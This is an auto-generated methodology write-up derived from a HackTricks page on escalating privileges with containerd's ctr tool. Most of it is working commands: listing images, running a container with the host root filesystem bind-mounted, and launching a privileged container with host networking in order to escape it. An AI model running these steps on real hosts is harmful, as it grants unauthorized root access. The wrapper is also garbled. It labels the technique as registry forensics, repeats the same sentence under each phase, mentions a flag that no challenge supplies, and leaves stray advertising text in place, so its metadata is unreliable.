# Containerd (ctr) Privilege Escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-16D82B608074D0C7`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/containerd-ctr-privilege-escalation.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/containerd-ctr-privilege-escalation.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

Go to the following link to learn what is containerd and ctr: {% content-ref url="../../network-services-pentesting/2375-pentesting-docker.md" %} 2375-pentesting-docker.md {% endcontent-ref %}

## Concept

Go to the following link to learn what is containerd and ctr: {% content-ref url="../../network-services-pentesting/2375-pentesting-docker.md" %} 2375-pentesting-docker.md {% endcontent-ref %}

## Objective

Reproduce the documented solution for Containerd (ctr) Privilege Escalation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PE 1
- PE 1 (command 2)
- PE 1 (command 3)
- PE 2

## Tools

docker

## Phases

### analysis: PE 1

if you find that a host contains the ctr command: You can list the images: And then run one of those images mounting the host root folder to it:

```bash
which ctr
/usr/bin/ctr
```

### analysis: PE 1 (command 2)

if you find that a host contains the ctr command: You can list the images: And then run one of those images mounting the host root folder to it:

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

### analysis: PE 1 (command 3)

if you find that a host contains the ctr command: You can list the images: And then run one of those images mounting the host root folder to it:

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

### analysis: PE 2

Run a container privileged and escape from it.\ You can run a privileged container as: Then you can use some of the techniques mentioned in the following page to escape from it abusing privileged capabilities: {% content-ref url="docker-security/" %} docker-security {% endcontent-ref %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the

```bash
ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/containerd-ctr-privilege-escalation.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/containerd-ctr-privilege-escalation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
